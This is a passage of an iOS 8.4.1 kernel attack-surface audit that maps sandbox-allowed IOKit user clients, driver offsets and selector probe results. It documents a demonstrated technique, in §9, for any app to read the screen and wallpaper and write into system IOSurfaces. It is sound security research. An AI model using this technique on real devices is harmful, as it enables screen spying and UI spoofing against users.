the accelerometer/ALS — gated action, `safeMetaCast` of the dictionary and of
each value, then store/validate. The PMU classes inherit the base
`setProperties`; their `copyEvent` implementations read their own sensor state
and only forward `matching` to the fallback path. No memory-safety issue.

---

## 5a. Sandbox state of the test device (measured 2026-11-15)

`IOServiceOpen` succeeding from an injected app does **not** by itself prove
stock reachability, so I measured the process's actual confinement with
`sandbox_check(pid, op, filter_type, arg)` from inside the injected app
(Fruit Ninja Lite, uid 501):

```
file-read-data /private/var/root/x                                   ->  1 denied
file-read-data /private/var/mobile/Library/SMS/sms.db                ->  0 allowed
file-read-data /private/var/mobile/Containers/Data/Application/x/y   ->  1 denied
iokit-open (type 0) "IODARTMapper"                                   ->  0
iokit-open (type 0) "AppleKeyStore"                                  ->  0
iokit-open (type 0) "IOMobileFramebuffer"                            ->  0
iokit-open (type 0) "no-such-class-xyz"                              ->  0
```

So the sandbox **is live** (unmatched paths default-deny) but the profile is
**not stock**: it grants a blanket `iokit-open` (even for a class name that
does not exist) and reads of the shared mobile Library. `sandbox_check` filter
types 10-12 return `-1` (EINVAL) on this build, i.e. there is no
class-filtered variant to test per-class allowlisting, and the profile
`.sb` files are gone from the device (`/System/Library/Sandbox` and
`/usr/share/sandbox` do not exist).

**Consequence for this report.** "Reachable from a third-party app" here means
"reachable from an app-context process on this jailbroken, non-stock-profile
device". On a stock 8.4.1 sandbox it additionally requires the app profile to
allow that `iokit-open` class, which I could not verify. What *is* verified is
that the user-client code paths themselves (IODARTMapper selectors 10-14,
IOHIDEventService selectors 0-3) contain no entitlement check.

**Reproducer:** `poc/sbx_check.c` (sandbox_check sweep), `poc/sbx_map.c`
(open-only UC matrix).

---

## 6. DEFINITIVE: the stock iOS 8.4.1 (12H321) app sandbox allowlist, 2026-11-15

This decides reachability for everything above and re-prioritises the work.

### Source
The shipped third-party-app profile for this exact build is `container.sb`.
It is not on the device any more (`/usr/local/share/sandbox/` — the path
`sandboxd` uses, see the binary's `/usr/local/share/sandbox/%s.sb` — was
removed along with `/System/Library/Sandbox` and `/usr/share/sandbox`).
Recovered from the public reversed-profile set
`malus-security/ios-sandbox-profiles`, directory
`iPad2,1_8.4.1_12H321/container.sb` (same OS build 12H321; `container.sb`
ships with the build, not per-device — assumed identical for iPhone5,1).
Saved as `artifacts/container_8.4.1.sb` (118,903 bytes). Cross-check: the
same file for 8.0.2/8.1.x/etc. in that repo has the same shape, and the
`IOSurfaceAcceleratorClient` / `AppleJPEGDriverUserClient` entries are
consistent with WebKit's public `com.apple.WebProcess.sb.in`, which also
allows `AppleJPEGDriverUserClient`.

### The entire iokit-open rule

```
(allow iokit-open
	(iokit-user-client-class "AppleJPEGDriverUserClient")
	(iokit-user-client-class "IOSurfaceRootUserClient")
	(iokit-user-client-class "IOSurfaceSendRight")
	(iokit-user-client-class "IOSurfaceAcceleratorClient")
	(iokit-user-client-class "IOMobileFramebufferUserClient")
	(iokit-user-client-class "AppleKeyStoreUserClient")
	(iokit-user-client-class "IOAccelSharedUserClient2")
	(iokit-user-client-class "IOAccelContext")
	(iokit-user-client-class "IOAccelDevice")
	(iokit-user-client-class "IOAccelSharedUserClient")
	(iokit-user-client-class "IOAccelSubmitter2")
	(iokit-user-client-class "IOAccelContext2")
	(iokit-user-client-class "IOAccelDevice2")
	(iokit-user-client-class "IOHIDLibUserClient")
	(extension "com.apple.security.exception.iokit-user-client-class")
	(iokit-user-client-class "AppleMobileFileIntegrityUserClient")
	(require-all
		(iokit-user-client-class "RootDomainUserClient")
		(require-entitlement "com.apple.private.signing-identifier"
			(entitlement-value "com.apple.mobilemail")))
	(require-all
		(iokit-user-client-class "com_apple_driver_FairPlayIOKitUserClient")
		(require-any ... iBooks / iTunesU / container2 ...)))
```

Absent (grep-confirmed): `IODARTMapperClient`, `IOHIDEventServiceUserClient`,
`AppleH4CamInUserClient`, `IOHIDResourceDeviceUserClient`,
`AppleMultitouchSPIUserClient`. (`IOHIDLibUserClient` *is* allowed — the
token/queue class from §2 — but its service, `IOHIDDevice`, does not exist on
this device.)

### The mechanism is class-filtered, and the kernel enforces it
Measured from inside the app with `sandbox_check` and with a profile we apply
to ourselves at runtime (`sandbox_init`), which settles the "is the device's
sandbox really the gate" question:

```
(iokit-user-client-class "IODARTMapperClient") deny  ->  open = 0xE00002E2
                                                          (kIOReturnNotPermitted)
                                                          IOMobileFramebuffer = OK
                                                          AppleJPEGDriver     = OK
(deny iokit-open)                                    ->  all three denied
```

So (a) the kernel does perform an `iokit-open` sandbox check inside
`IOServiceOpen`/`newUserClient`, (b) it passes the **user-client class name**
(not the service name: `sandbox_check(pid,"iokit-open",0,"IODARTMapper")`
returned 0 while the real open was denied), and (c) a profile can single out
one class. `sandbox_check` filter types 10-12 are `EINVAL` on this build, so
the public `sandbox_check` API cannot exercise the class filter — `sandbox_init`
could.

The device's *own* app profile is not stock: it lets the app open classes the
stock list does not (`IODARTMapperClient`, `IOHIDEventServiceUserClient`,
`AppleH4CamIn`, ...), allows reading the shared mobile Library (SMS db), and
denies `/private/var/root` and other apps' containers. That is why the DART
and HID clients opened during this investigation.

### Consequences
* `IOHIDEvent::withBytes` (§4): **not** stock-app-reachable. Reachable on a
  jailbroken/unsandboxed device or after a sandbox escape.
* `IODARTMapper` getMappings leak (§5): **not** stock-app-reachable, same
  condition. The driver has no entitlement check; the sandbox is the gate.
* `IOHIDLibUserClient` token path (§2): allowed by the profile, but the
  service does not exist here, so still unreachable on this device.

### Where stock-exploitable work should go
The classes a stock app *may* open are exactly: `AppleJPEGDriverUserClient`,
`IOSurfaceRootUserClient`, `IOSurfaceSendRight`, **`IOSurfaceAcceleratorClient`**,
`IOMobileFramebufferUserClient`, `AppleKeyStoreUserClient`, the `IOAccel*`
family, `IOHIDLibUserClient` (service absent), `AppleMobileFileIntegrityUserClient`,
`RootDomainUserClient` (mail only), FairPlay (iBooks/iTunesU only).

`IOSurfaceAcceleratorClient` (= the AppleM2ScalerCSCDriver user client, §5's
neighbour) is the most interesting: it is allowed to *every* app and exposes
12 methods, including `user_transform_surface`, `user_set_filter`,
`user_condition_signal`, `user_configure_performance_stats`,
`user_get_profiler_database(void *, IOByteCount)` and
`user_k2k_tests(K2KTestsArguments *, IOByteCount)` (a "kernel-to-kernel"
self-test). In a later iOS the same class had CVE-2020-9964
(`user_get_histogram` treated a caller value as a kernel pointer). The 8.4.1
`user_k2k_tests` path (`0x8054f610`) checks only `len == 0x1000` and
`*(u32*)arg < 0x400` before using the pointer, which is worth finishing: the
open question is whether the dispatcher passes `structureInput` (a kernel
buffer, safe) or `scalarInput[0]` (attacker pointer). Not yet resolved, and
not yet tested on-device (a wrong test could panic the kernel).

---

## 7. Stock-reachable Scaler UC audited on-device — no primitive, 2026-11-15

Follow-up to §6: `IOSurfaceAcceleratorClient` is on the stock allowlist, so it
was the first stock-reachable target. Static picture:

* The UC does **not** override `externalMethod`: per the kernel
  `IOUserClient` vtable (0x803a4290), `externalMethod` is slot **+0x348**
  (0x80328c21) and `getExternalMethodForIndex` is **+0x37c**. This build keeps
  the base `externalMethod`; the UC overrides `getExternalMethodForIndex`
  (+0x37c = `0x8054f65c`), which bounds-checks `selector <= 9` and returns
  `table + selector*24` from a heap table built at boot by `0x8054f168`
  (10 entries, 24 bytes each). The base then calls
  `dispatch->function(target, reference, args)` at 0x80328e50 — the ordinary
  IOKit convention. (My earlier note said +0x340; that was a vtable-base
  offset error, corrected here.)
* Consequence: the "user pointer" argument of these methods is
  `args->structureInput` (the kernel-side copy), *not* a scalar. This is
  confirmed on-device below and resolves the open question from §6: **no
  attacker-controlled pointer**.

On-device probe (`poc/scaler_probe.c`, only null scalars and kernel-owned
0x1000 structure inputs, no non-null scalar pointers):

| sel | result |
|---|---|
| 0, 10, 11 | `kIOReturnUnsupported` (0xE00002C7) |
| 1 | `kIOReturnBadArgument` for every shape |
| 2, 3 | Unsupported with no args; BadArgument with args |
| 4, 5, 6, 8 | BadArgument for every shape |
| **7** | **success with exactly 1 scalar** (`0x1000`); BadArgument otherwise |
| **9** (`user_k2k_tests`) | BadArgument without the 0x1000 struct; with it, **`kIOReturnNotPermitted` (0xE00002E2)** |

The sel-9 result is the decisive one: passing `scalarInput[0]=0` together with
the 0x1000 structure still yields `NotPermitted`, not the method's own null
check (`BadArgument`). So the buffer argument is the structure input (kernel
copy), and the method is permission-gated on top. No arbitrary-pointer
primitive, and no panic. `user_k2k_tests` cannot be driven by an app on
8.4.1.

Net: the Scaler UC is stock-reachable but this build exposes no usable
user-triggerable memory-safety bug through these selectors. The remaining
stock allowlist (AppleJPEGDriver, IOSurfaceRoot, IOMobileFramebuffer,
IOAccel*, AppleKeyStore, AMFI) is untouched and is the correct place to
continue a stock-exploitable search.

---

## 8. Stock-reachable AppleJPEGDriverUserClient mapped — no kernel primitive, 2026-11-15

Second stock-allowed target (see §6). `AppleJPEGDriverUserClient` is allowed to
every app; it is the image codec UC.

### Interface
The UC vtable is **0x807655d8** (verified by the kernel's fixed slot layout:
`getExternalMethodForIndex` at +0x37c = 0x8075b409). Its overrides:
`initWithTask` (+0x350 = 0x8075b345, +0x354 = 0x8075b37d), `clientDied`
(+0x35c = 0x8075b441), `getExternalMethodForIndex` (+0x37c = 0x8075b409),
`getExternalTrapForIndex` (+0x38c = 0x8075b205), and +0x3a0/+0x3a4
(0x8075b0f5 / 0x8075b45d). It does **not** override `externalMethod`.

`getExternalMethodForIndex` accepts `selector <= 4` and returns entries from a
24-byte table at **0x807659b0**:

| sel | entry fields | handler | meaning |
|---|---|---|---|
| 0 | no args | 0x80759589 | trivial (returns constant) |
| 1 | in 0x58 / out 0x58 | 0x8075b385 | `startDecoder(AppleJPEGDriverIOStruct *, ...)` → 0x8075a718 |
| 2 | no args | 0x8075958d | trivial |
| 3 | in 0x58 / out 0x58 | 0x8075b3b1 | `startEncoder` → 0x8075aa40 |
| 4 | in 0xd8 / out 0xd8 | 0x8075b3dd | `startEncoderExt(AppleJPEGDriverIOStructExt *)` → 0x8075ac74 |

### Input handling
The handlers pass `r1` (the kernel's `reference`, i.e. the structure input
copy — 0x58/0xd8 < 4096, so the trap copies it inline into kernel memory) and
`r2` (the argument block) to the driver. `startDecoder` (0x8075a718)
dereferences the struct and validates before touching hardware:

* struct != NULL; `[+0x04]` (input size) != 0; `[+0x0c]` >= 7;
* `[+0x14]` and `[+0x18]` != 0; `[+0x4c]` and `[+0x50]` != 0;
* `[+0x24] < 0x2000` and `[+0x28] >= 0x2000`;
* `[+0x2c] <= 4` (subsampling enum, dispatched through a TBB).

It then copies the struct fields into a kernel `JpegRequest` (fields at
+0xb4/+0xb8/+0xbc/+0xc0/+0xcc/+0xd0/+0x10c/+0x110, the 4-word rect at
struct+0x30 into request+0x08) and queues it. Buffer setup is done later by
`setupBuffersForCoding_gated`, which performs the alignment, continuity and
plane-size checks (their log strings are quoted in the kext: "bytesPerRow and
width incompatible", "dest surface is too small", "dest surface continuity
check failed", "excessively large Luma buffer", "Dest Address is not 4096 byte
aligned", ...) and programs `IODMACommand` IOVA segments.

### Assessment
No field of the input struct is treated as a kernel pointer. All user data is
a kernel-side copy; all DMA is expressed as DART-mapped IOVA segments for the
referenced IOSurfaces, so a size/offset error stops at the IOMMU rather than
reaching adjacent physical memory. I found no missing check that yields a
kernel read/write. The residual (logical) risk in this driver is
cross-surface/other-process IOSurface access via global surface IDs, which is
an IOSurface-level design property, not a kernel memory primitive.

The untouched stock-reachable remainder is `IOSurfaceRootUserClient`,
`IOMobileFramebufferUserClient`, `IOAccel*`, `AppleKeyStoreUserClient` and
`AppleMobileFileIntegrityUserClient`.

**Correction carried into this section:** the kernel `IOUserClient` vtable
layout is `externalMethod` at +0x348 and `getExternalMethodForIndex` at +0x37c
(symbolized from `__ZTV12IOUserClient` = 0x803a4290). Earlier offsets in this
report that used +0x340 for `externalMethod` were off by one vtable slot.

---

## 9. STOCK-REACHABLE: any app can read system/other-process IOSurfaces
##    (screen-sized surface included) by enumerating 32-bit IDs, 2026-11-15

This is the first issue found that needs **no sandbox bypass**: the stock
`container.sb` (§6) allows `IOSurfaceRootUserClient` to every app.

### Result
`IOSurfaceLookup(id)` on iOS 8.4.1 resolves *global* 32-bit surface IDs with
no ownership check. A sandboxed app (uid 501) can simply enumerate them:

```
HIDIX id=3  real=3  640x1136 bpr=2688 fmt=42475241 base=0x5bc000 seed=5218
      rw=-536870196 READ 140f11ff 140f10ff
```

* 640x1136 BGRA is exactly the iPhone5,1 panel resolution -> this is the
  display/framebuffer-class surface. Read-only lock succeeds and pixels are
  returned; read-write lock returns `kIOReturnCannotLock` (0xE00002CC), i.e.
  the read leak is available, write is not (via this path).
* The same set of IDs 1..13 (same sizes, same first bytes) is observed from
  two *different* apps (Fruit Ninja Lite and Preferences), neither of which
  created them -> they are system surfaces, and the namespace is global.
* Other readable surfaces seen: 744x1392 BGRA (id 8), 186x348 (id 9),
  476x41 (id 10), 59x88 (id 5), plus 64x64 helper surfaces. One 64x64 surface
  (id 2) contains the ASCII string "TERMINAL" in its first bytes.
* IDs are small sequential integers, so enumeration is trivial and cheap.

### Impact
A stock sandboxed app can capture the current display content (including
whatever is on screen at the time it runs, the app-switcher snapshot, banners,
etc.) and read other processes'/system surfaces, without any entitlement. On
iOS this is the kind of access normally reserved for SpringBoard/backboardd.
It is an information disclosure / privacy break, **not** kernel memory
corruption: the mapped pages are the surface's own pages, and the kernel-side
pointers are not exposed.

This is a known design property of old iOS (global 32-bit IOSurface IDs,
`IOSurfaceLookup` without a send right); later iOS moved to 64-bit IDs and
`IOSurfaceLookupFromMachPort` and hardened the user client. It is reported
here because it is stock-reachable on 8.4.1 and was found while auditing the
allowed surface; it is not claimed as a new CVE.

### Reproducers
`poc/isurf_probe.c` (create + property dump + neighbour lookup) and
`poc/isurf_scan.c` (enumerate IDs 1..64, metadata + read-only pixel read).
Both run inside a stock-sandboxed app with no entitlements.

### Kernel escalation not demonstrated
Freeing a looked-up surface requires ownership, and the surface pages are
mapped read-only for a non-owner here, so this does not by itself give a UAF
or kernel r/w. Escalation would need a separate IOSurface lifetime bug.

### Proof of concept (captured on the device)
`poc/isurf_cap.c` looks up surfaces 3 and 8 by ID, read-locks them and dumps
the pixels. Converted to PNG:

* `evidence/isurface_screen_capture.png` (640x1136, id 3): the **live screen**
  - status bar (time, battery, WiFi), the app-switcher thumbnails (Messages,
  Calendar, Photos) and a "No SIM Card Installed" alert over Preferences.
* `evidence/isurface_wallpaper.png` (744x1392, id 8): the user's **wallpaper**
  (starry mountain image).

Both were captured from a stock-sandboxed app with no entitlements while the
Preferences app was in the foreground. This is screen capture + wallpaper read
on iOS 8.4.1 without any entitlement.

### Escalation: cross-process *write* via the IOSurfaceAccelerator (same stock app)
The read leak has a write counterpart, still with no sandbox bypass.
`IOSurfaceLookup(id)` returns a usable `IOSurfaceRef` for any *global* surface,
and the Scaler framework (also stock-allowed, `IOSurfaceAcceleratorClient`)
accepts arbitrary `IOSurfaceRef`s as source/destination:

* Same-process sanity: 64x64 red -> 64x64 blue, `IOSurfaceAcceleratorTransformSurface`
  returns 0 and the destination pixel becomes `0xFFFF0000` (COPIED).
* Cross-process write into the global wallpaper surface (id 8, owned by
  SpringBoard/backboardd, not by us): fill a 744x1392 source with magenta,
  transform into id 8, then read id 8 back:
  `WRITE-OK p0=ffff00ff p1=ffff00ff` (read at 50 ms, persists).
* Restore: blit the previously captured wallpaper frame back into id 8:
  `transform kr=0 ... dst px=ff131318 (wanted ff131318) RESTORED`.

So the accelerator writes through DMA and does not honour the surface's
read-only lock (`IOSurfaceLock(kIOSurfaceLockReadWrite)` on a non-owned surface
returns `kIOReturnCannotLock`, but the Scaler writes anyway).

**Impact.** A stock app can (a) read the display and wallpaper, and
(b) draw into global system surfaces - UI spoofing/phishing over the screen or
wallpaper, and corruption of any daemon's global surface. App-created surfaces
are only reachable if they are marked global (`IOSurfaceIsGlobal`), so this is
bounded to the global surface set; the framebuffer and wallpaper are in it.
Still not kernel memory: the DMA targets the surface's own pages.

Reproducers: `poc/isurf_xf.c` (local blit), `poc/isurf_xf4.c` (magenta into
id 8 + verification), `poc/isurf_rst.c` (restore from a saved frame).

---

## 10. IOMobileFramebufferUserClient (stock-allowed) probed — no obvious hole, 2026-11-15

The other stock-allowed display class. Its `externalMethod` override
(0x80a9dfa1) computes `&sMethods[selector]` from a table stored in the client
at `[this+0x9c]` (copied from the driver instance at +0x6bc) and forwards to
the kernel `IOUserClient::externalMethod` with that dispatch entry. The
selector bound is `<= 0x3a` (59 methods).

On-device probe (`poc/iomfb_probe.c`) with no/few args: nearly every selector
returns `kIOReturnBadArgument` (0xE00002C2) - the interface is strictly
size-checked. Only these execute with trivial arguments:

| sel | args | result |
|---|---|---|
| 13 | 1 scalar | 0 |
| 20 | 2 scalars | 0 |
| 23 | 2 scalars | 0 |
| 26 | none | 0 |
| 36 | 1 scalar | 0xE00002DE |
| 37 | 1 scalar | 0 |
| 38 | 1 scalar | 0 |
| 39 | none | 0 |
| 53 | 2 scalars | 0 |

These look like getters/benign state queries; none writes an attacker buffer
or returns a pointer. No memory-safety issue was found in this pass, and the
strict argument checking makes casual fuzzing low-yield.

Reproducer: `poc/iomfb_probe.c`.

---

## 11. IOSurfaceRoot direct client: region + info-leak angles, both negative, 2026-11-15

Direct use of the root user client from a stock app (`IOServiceMatching
("IOSurfaceRoot")` opens fine; the UC's sMethods is the 20-byte dispatch table
at **0x8053cf80**, 12 entries; selector 0 is create with a variable structure
input and a 0x548 structure output):

* **Create works with an XML property dict.** `sel 0` with
  `<?xml ...><dict><key>IOSurfaceWidth</key>...` returns `kr=0`, 0x548 bytes.
  The first words are `{user base, 0, user ptr, 0, handle=surface ID, size,
  width, height}` - all userland values.
* **`IOSurfaceMemoryRegion` is ignored for user clients.** Creating 10
  surfaces with region strings `""`, `IOSurfaceSystemMemoryRegion`,
  `IOSurfaceDeviceMemoryRegion`, `IOSurface`, `System`, `Device`, `PPMPF`,
  `VRAM`, `Display`, `backlight` all succeed identically with normal DRAM
  mappings. So a user client cannot select a device memory region this way.
* **No kernel pointers in the surface info.** With the created handle (the
  surface ID, e.g. 51), `sel 2` returns the full 0x548 info struct; scanning
  all 0x548 bytes for words in `0x80000000-0x83ffffff` finds none. `sel 4/6/8`
  reject the same handle (different input shape), but nothing suggests a
  pointer leak.

Conclusion: the IOSurface root client does not hand out device-memory surfaces
or kernel addresses to apps on 8.4.1. The read/write primitive in §9 remains
limited to userland surface pages.

Reproducers: `poc/isurf_region.c`, `poc/isurf_root.c`.

---

## 12. Stock allowlist audit: complete, 2026-11-15

Covered every class the 8.4.1 `container.sb` allows (see §6):

| class | result |
|---|---|
| AppleJPEGDriverUserClient | 5 selectors, struct-only (kernel copy), extensive validation, IOMMU-bounded DMA; `startEncoderExt` also struct-only. No bug. (§8) |
| IOSurfaceRootUserClient | works directly; global-surface read/write via the Scaler (userland only); memory-region property ignored; no kernel pointers in 0x548 info. (§9, §11) |
| IOSurfaceAcceleratorClient | k2k/profiler pointers are structure inputs; k2k gated NotPermitted. (§7) |
| IOMobileFramebufferUserClient | 59 selectors strictly size-checked; only benign getters callable with trivial args. (§10) |
| AppleKeyStoreUserClient | opens, but most selectors return `kIOReturnNotPrivileged` (0xE00002C1); 25/32/37 succeed with no data; no memory primitive. |
| IOAccel* / IMGSGX543 / AppleS5L8950X | no matching services on this A6/8.4.1 stack. |
| IOAccelRestart / IOAccelShared | services absent. |
| IOHIDLibUserClient | allowed, but no IOHIDDevice service exists here. (§2) |
| AMFI / RootDomain / FairPlay | entitlement-scoped (mobilemail / iBooks / iTunesU) by profile. |

Defects found overall, with true reachability:
1. `IOHIDEvent::withBytes` (kernel spin / latent OOB read) - **sandbox-gated**, needs bypass. (§4)
2. `IODARTMapper` IOVA->phys leak - **sandbox-gated**, needs bypass. (§5)
3. Global-IOSurface read (screen/wallpaper) + write via the Scaler - **stock-reachable**, userland only, not kernel memory. (§9)

No stock-reachable kernel memory-corruption bug was found. The remaining
kernel-relevant avenue is a lifetime/race bug (page-UAF or client-UAF), which
is a timing hunt rather than a static audit, or services not present on this
device.

Reproducer for this section: `poc/akey_probe.c`, `poc/accel_enum.c`.

---

## 13. IOMobileFramebuffer handler audit (less-mined class) — no primitive, 2026-11-15

Following the novelty check (IOSurface is publicly mined: CVE-2016-4625 task_t
UAF, CVE-2017-6979 createSurface locking race - the latter's pre-fix lock
placement is present in 8.4.1), IOMFB was picked as the least-mined
stock-allowed class. Its UC passes selectors 0..0x3a to a per-instance dispatch
table, so I attacked the handlers directly via their pretty-function strings
(which also fixed an earlier base error: the IOMFB kext is at 0x80a94000, the
string base used earlier was 0xc000 too high).

Handlers holding pointer-like arguments:

* `s_hdcp_send_request` (wrapper 0x80a9d124, impl 0x80a9ddf8): takes four
  scalars and calls
  `IOMemoryDescriptor::withAddressRange(scalar0, scalar1, 1, [uc+0x80])`
  (stub at 0x80a9e674 -> 0x80314720). That is a **user address+length** into a
  kernel memory descriptor.
* `s_hdcp_get_reply` (wrapper 0x80a9d16c, impl 0x80a9deac): same shape with a
  2-direction descriptor and returns `{size,0}` to scalarOutput.
* `set_hotplug_notify` (0x80a9da80): consumes the base `reference` (the
  structure-input copy), not a raw scalar.

Why it is not reachable / not a bug:
* Both HDCP handlers first read `[uc+0x170]` (send) / `[uc+0x174]` (reply) and
  return an error if zero. A full scan of this kext shows those fields are only
  ever written as zero in the constructors; no selector sets an HDCP session.
  On a device with no external display the HDCP path stays dead.
* `[uc+0x80]` is the IOUserClient task field (base-managed, zeroed by the UC
  ctor, set by the base `initWithTask`), so even if reachable the descriptor
  would be bound to the caller's task and only accept user memory.

No memory-safety primitive was found in the IOMFB handlers examined. The
remaining IOMFB selectors (swap input/rect validation, display size/power
paths) are the next thing to read if this class is revisited.

Novelty status of everything we hold: `withBytes` and the DART getMappings leak
have no matching public CVE (both sandbox-gated); the IOSurface kernel bugs on
this build are public (CVE-2016-4625 / CVE-2017-6979); the screen read/write is
old-iOS design, not a CVE.

---

## 14. Sandbox-bypass attempt: stock-profile testbed built, but this device cannot validate it, 2026-11-15

Approach: read the stock `container.sb` (§6) and apply it to our own process at
runtime with `sandbox_init(profile, 0, &err)`, then measure what a process under
the stock profile can still do. `sandbox_init` succeeds (takes ~13 s to compile
the 118 KB profile).

What the testbed *does* prove:
* After applying the profile, `IOServiceOpen(IODARTMapper)` returns
  `kIOReturnNotPermitted` and `sandbox_check(pid,"iokit-open",...)` = 1, while
  `IOSurfaceRoot` still opens. The kernel genuinely enforces the profile's
  `iokit-open` class filter, confirming the reachability model used throughout
  this report.

Why it cannot validate a stock sandbox escape here:
* The jailbroken launch environment grants broad sandbox **extensions** that
  are honoured on top of the profile, and it does not put us in an app
  container (`HOME=/var/mobile`, not `.../Containers/Data/Application/...`).
  Measured after confinement: writes to `/private/var/tmp`, `/usr/lib`,
  `/private/var/mobile/Media`, `/private/var/mobile/Library/Preferences`
  all succeed (they are Unix-writable on this device), and
  `bootstrap_look_up("com.apple.mobile.installation_proxy")` succeeds even
  though that name is **absent** from the profile.
* Static reading of the profile explains it: the file and mach rules end with
  catch-alls guarded by extension classes -
  `(extension "com.apple.security.exception.files.absolute-path.read-write")`
  for writes and
  `(require-all (extension "com.apple.security.exception.mach-lookup.global-name")
  (global-name-regex #".+"))` for mach lookups. A process holding those
  extensions (as this jailbroken launch does) bypasses the per-path/per-service
  lists by design.

Conclusion: a **faithful** stock-app sandbox testbed cannot be built on this
device - the extension set is neither enumerable nor revocable from userland.
Any bypass found here would not generalise. Static profile analysis remains
valid: the stock surface is (a) the app container rw extension, (b) the
per-service mach list plus entitlement-gated entries, (c) the iokit class list
from §6, and (d) the entitlement/extension-guarded file rules (iTunes, Mail,
Safari, Notes, Maps, etc.).

Reproducers: `poc/sbx_stock.c` (applies container.sb, probes iokit/files/mach/
ports). The profile itself: `artifacts/container_8.4.1.sb`.

---

## 15. `AppleMobileFileIntegrityUserClient` audited (stock-allowed, gated) — 2026-11-15

§6/§12 listed this class as stock-allowed but it had never been opened or
audited, so it was the first target for a stock-reachable kernel bug.

Device: `AppleMobileFileIntegrity` service exists; `IOServiceOpen` types 0-3
all succeed and create the UC (so it is reachable in principle).

Kernel side: the kext is at kernelcache file 0x647000, `__TEXT` VA
0x8068f000 (`AppleMobileFileIntegrity-134.40.2`). Its UC overrides
`externalMethod` at 0x8068ffec and forwards to `IOUserClient::externalMethod`
with a 5-entry dispatch table at 0x806aa5ce:

| sel | handler | scalar in | struct in | scalar out | struct out |
|-----|---------|-----------|-----------|------------|------------|
| 0,1 | NULL (unrecognised) | - | - | - | - |
| 2   | 0x80690050 `loadTrustCache` | 0 | variable | 0 | 0 |
| 3   | 0x80690138 `loadJitCodeDirectoryHash` | 0 | 0x14 | 0 | 0 |
| 4   | 0x80690230 | 0 | 0 | 0 | 0 |

`loadTrustCache` (sel 2):
* reads `[UC+0x7c]`; if it is **zero**, it runs the real entitlement check:
  `current_proc()` + entitlement `com.apple.private.amfi.can-load-trust-cache`,
  else it logs `%s: process %d not allowed to load trust cache` and returns
  `0xE00002C1` (NotPrivileged);
* if `[UC+0x7c]` is nonzero it skips the check and calls
  `copyTrustCacheFromInputArguments` (0x8069025c) then
  `AppleMobileFileIntegrity::loadTrustCache` (0x80692754).

`[UC+0x7c]` is set in `initWithTask` (0x8068ff9c) from a lookup of the string
`"root"` (0x80693d63) against the connecting task. Measured consequence:

```
uid=0   : sel2 returns 0xE00002C2 (BadArgument, i.e. parser reached)
uid=501 : sel2 returns 0xE00002C1 (NotPrivileged, gate enforced)
```

so the shortcut is a uid==0/privileged-client path, **not** a logic flaw a
stock app can take (a stock app is uid 501). sel3 is independently gated on
`jit-codesigning` (and on a JIT trust cache existing). sel4 is a zero-argument
method (returns success) and loads nothing.

The trust-cache parser itself also validates the image3 DATA payload size as
`0x18 + count*20 == payloadLen` (32-bit arithmetic) before `IOMalloc`+memcpy;
because the payload must already be > 0x17 bytes, a 32-bit wrap cannot produce
a small allocation with a large copy. So even with the entitlement this path
does not obviously break memory safety. Pending deeper review of the image3
parser (0x80690688/0x80690b04/0x80690b1c), AMFI is a **negative**.

Reproducers: `poc/amfi_probe.c` (open per type), `poc/amfi_call.c` (call
selectors 2-4 as root or as uid 501).

---

## 16. Correction: the GPU stack is present and stock-reachable, 2026-11-15

Earlier (§6/§12) the `IOAccel*` family was dismissed as "no matching services
on this A6/8.4.1 stack". That test matched the **user-client class names**
(`IOAccelDevice2`, `IOAccelContext2`, ...) as IOService class names, which they
are not. A full IORegistry walk (`poc/svc_list.c`) shows the GPU stack is very
much present:

```
AppleARMIODevice
  SGXDriver543RC2                  <- service (com.apple.driver.IMGSGX543RC2)
    IOAccelDevice                  <- existing user clients (children)
    IMGSGXSharedUserClient
    IMGSGXGLContext
```

`IOServiceOpen(SGXDriver543RC2, task, type)` maps as:

| type | user-client class | on stock allowlist? |
|------|-------------------|---------------------|
| 0 | `IMGSGXGLContext` | no, but base `IOAccelContext` is |
| 1 | `IOAccelDevice` | **yes, directly** |
| 2 | `IMGSGXSharedUserClient` | no, but base `IOAccelSharedUserClient` is |
| 3+ | `kIOReturnUnsupported` | - |

Runtime under the stock profile (applied with `sandbox_init`, uid 501):
`IODARTMapper` stays denied (`0xE00002E2`) while types 0, 1 and 2 all open. So
the accelerator subclasses are reachable because the iokit-open class check is
satisfied by their allowlisted base classes; the class filter is a base-class
allowlist, not a derived-class list.

Kexts:
* `com.apple.iokit.IOAcceleratorFamily` (158.7), `__TEXT` VA 0x80aaa000;
* `com.apple.driver.IMGSGX543RC2`, `__TEXT` VA 0x80acd000.

Static map (UC vtables found by the three-word `IOUserClient` base-method
signature `registerNotificationPort`/`initWithTask`x2 at +0x34c/+0x350/+0x354):
* IOAcceleratorFamily has six UC vtables; three of them override
  `externalMethod` with a **single-method shim** that handles only selector 6
  (dispatch entry at 0x80ac0f88: func 0x80aacf55, all counts 0) and one handles
  only selector 0 (dispatch entry at 0x80ac34c0: func 0x80abb3c1, struct
  in/out both variable). The IMGSGX543RC2 kext has two UCs with the same two
  shims.
* The shims forward to `IOUserClient::externalMethod` with a built-in
  `IOExternalMethodDispatch` for that one selector; every other selector is
  rejected before any handler runs.

Interpretation: the GPU control plane is mostly **memory-mapped** (shared
rings/doorbells) rather than method-call based, so the kernel-side method
surface is small but real. sel6's handler (0x80aadff8) walks channel state and
looks like the GPU-hang/restart path; it was **not** called on-device.

This is a genuine new stock-reachable kernel surface that the earlier audit
missed. Next work items: map type->class->method exactly, then audit the
shared-memory setup and the command-ring/event paths (the parts that parse
attacker-controlled data).

---

## 17. Sandbox-extension issuing under the stock profile, 2026-11-15

8.4.1 exports the full extension API from libsystem_sandbox (in the shared
cache): `sandbox_extension_issue_file`, `_issue_mach`,
`_issue_iokit_user_client_class`, `_issue_posix_ipc`, `_issue_generic`,
`_consume`, `_release`.

With the stock `container.sb` applied and uid 501:

| issue call | result |
|---|---|
| `com.apple.security.exception.iokit-user-client-class` / IODARTMapperClient | NULL, EACCES |
| `com.apple.security.exception.iokit-user-client-class` / IOHIDEventServiceUserClient | NULL, EACCES |
| `com.apple.security.exception.mach-lookup.global-name` / com.apple.iosdiagnosticsd | NULL, EACCES |
| `com.apple.security.exception.files.absolute-path.read-write` / "/" | NULL, EACCES |
| `com.apple.app-sandbox.read-write` / an arbitrary path | succeeds, consume succeeds |

So the exception classes the profile's catch-alls test are **not** issuable by
a stock app; the class that is issuable does not satisfy those catch-alls (the
broad file rules require `com.apple.security.exception.files.*` or a
`com.apple.sandbox.container` extension plus a container path regex). No
self-service class-filter bypass.

Token format (first full token observed):

```
<20-byte hex>;00000000;00000000;00000020;<class>;00000001;01000003;<fileid>;<path>
```

